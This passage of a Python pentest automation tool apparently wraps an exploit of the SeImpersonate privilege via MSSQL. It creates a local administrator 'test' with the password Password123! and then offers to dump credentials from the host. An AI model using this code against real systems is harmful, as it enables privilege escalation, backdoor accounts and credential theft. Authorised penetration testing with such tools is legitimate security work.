) -> None:
    """Execute command to exploit SeImpersonate via MSSQL."""
    try:
        completed_process = shell.run_command(command, timeout=300)
        if completed_process and completed_process.returncode == 0:
            output_str = strip_ansi_codes(completed_process.stdout or "")
            if "successfully" in output_str:
                marked_host = mark_sensitive(host, "hostname")
                print_success(
                    f"Test user with password Password123! added as local admin on host {marked_host}"
                )
                shell.ask_for_dump_host(domain, host, "test", "Password123!", "True")
            else:
                print_error(
                    'Exploit command ran but "successfully" message not found in output.'
                )
                if output_str:
                    print_info(f"Output: {output_str.strip()}")
                if completed_process.stderr:
                    print_error(f"Stderr: {completed_process.stderr.strip()}")
        else:
            print_error("Error executing MSSQL impersonate exploit.")
            error_message = (
                completed_process.stderr.strip()
                if completed_process and completed_process.stderr
                else completed_process.stdout.strip()
                if completed_process and completed_process.stdout
                else ""
            )
            if error_message:
                print_error(f"Details: {error_message}")
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error executing netexec.")
        print_exception(show_locals=False, exception=e)
